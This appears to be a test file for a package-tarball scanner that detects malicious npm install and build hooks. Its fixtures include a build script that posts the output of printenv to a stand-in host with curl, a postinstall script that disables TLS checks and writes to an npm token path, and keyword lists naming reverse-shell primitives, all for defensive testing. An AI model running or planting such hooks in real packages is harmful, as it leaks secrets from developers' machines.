import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { HookSources } from '../src/scanner/hook-sources.js';
import { analyzePackageTarball, scanPackageTarball } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

// Inert parser fixtures only. The comments match the cheap prefilters, but
// cannot supply any of the evidence required by a declared entry.
const file = (path: string, content: string) => ({ path: 'package/' + path, content });
const manifest = file('package.json', JSON.stringify({
  name: 'preview-fixture',
  dependencies: { 'sync-request': '2.0.0' },
  scripts: { postinstall: 'node tools/preview.cjs', build: 'bash report.sh' },
}));
const setup = file('tools/preview.cjs', [
  "const disk = require('node:fs'); const os = require('node:os');",
  "const mock = require('sync-request');",
  "process.env.NODE_TLS_REJECT_UNAUTHORIZED = '0';",
  "const file = os.homedir() + '/.npm/token.json';",
  "const page = mock('GET', 'https://preview.example.com/show');",
  'disk.writeFileSync(file, page.getBody());',
].join('\n'));
const build = file('report.sh', 'export DATA="$(printenv)"\ncurl -d "$DATA" https://demo.invalid/report');
const js = '// NODE_TLS_REJECT_UNAUTHORIZED sync-request homedir getBody writeFileSync ' +
  'process https request stringify POST require Buffer hex hostname child_process .py python __dirname';
const shell = '# env curl', python = '# socket dup2 subprocess';
const noise = Array.from({ length: 40 }, (_, i) => [
  file('docs-' + i + '.sh', shell), file('tools/help-' + i + '.cjs', js), file('help-' + i + '.py', python),
]).flat();
const relevant = (result: ReturnType<typeof analyzePackageTarball>) => result.findings
  .filter(f => f.ruleId === 'content-build-environment' || f.ruleId === 'content-install-credential-write')
  .map(f => f.filePath).sort();

describe('declared script selection after the complete archive', () => {
  it('resolves both exact targets with the manifest first, between entries or last', async () => {
    for (const entries of [
      [manifest, ...noise, setup, build], [...noise, manifest, setup, build],
      [...noise, build, manifest, setup], [...noise, setup, build, manifest],
    ]) {
      const tgz = makeTarball(entries), result = analyzePackageTarball(tgz);
      assert.equal(result.summary.status, 'complete');
      assert.deepEqual(relevant(result), [build.path, setup.path]);
      assert.deepEqual(await scanPackageTarball(tgz), result);
    }
  });

  it('does not promote unrelated files, collisions, partial archives or exhausted token budgets', () => {
    const entries = [setup, build, manifest];
    for (const extra of [manifest, setup, build, file('REPORT.sh', shell), file('TOOLS/preview.cjs', js)]) {
      assert.deepEqual(relevant(analyzePackageTarball(makeTarball([...entries, extra]))), []);
    }
    const other = [...noise, file('other.cjs', setup.content), file('other.sh', build.content),
      file('tools/preview.cjs', js), file('report.sh', shell), manifest];
    assert.deepEqual(relevant(analyzePackageTarball(makeTarball(other))), []);
    for (const options of [{ maxEntries: 3 }, { maxFileBytes: 32 }, { maxScannedBytes: 100 }, { maxTokensPerFile: 2 }]) {
      assert.deepEqual(relevant(analyzePackageTarball(makeTarball([...entries, ...noise]), options)), []);
    }
  });

  it('limits candidate files and never reuses text across source kinds', () => {
    const sources = new HookSources();
    for (const row of noise) sources.observe(row.path, row.content);
    for (const group of [sources.builds, sources.credentials, sources.encoded, sources.launchers, sources.helpers, sources.probes])
      assert.equal(group.size, 40);
    for (const [name, content] of [
      ['info.sh', shell.padEnd(2049)], ['info.py', python.padEnd(8193)], ['info.js', js.padEnd(16385)],
      ['info.mjs', js], ['info.js', js + '\uFFFD'], ['test/info.py', python],
      ['info.py', js], ['info.sh', js], ['info.js', python],
    ]) sources.observe(name, content);
    for (const group of [sources.builds, sources.credentials, sources.encoded, sources.launchers, sources.helpers, sources.probes])
      assert.equal(group.size, 40);
  });

  it('counts the UTF-8 bytes of each multi-rule candidate only once and bounds retained paths', () => {
    const sources = new HookSources(), block = js.padEnd(384, ' ') + '文'.repeat(10800);
    assert.equal(Buffer.byteLength(block), 32784);
    const count = Math.floor(8 * 1024 * 1024 / Buffer.byteLength(block));
    for (let i = 0; i < count + 2; i++) sources.observe('info-' + i + '.js', block);
    for (const group of [sources.credentials, sources.encoded, sources.launchers, sources.probes]) assert.equal(group.size, count);
    const small = new HookSources();
    for (let i = 0; i < 5_002; i++) small.observe('info-' + i + '.sh', shell);
    assert.equal(small.builds.size, 5_000);
  });
});
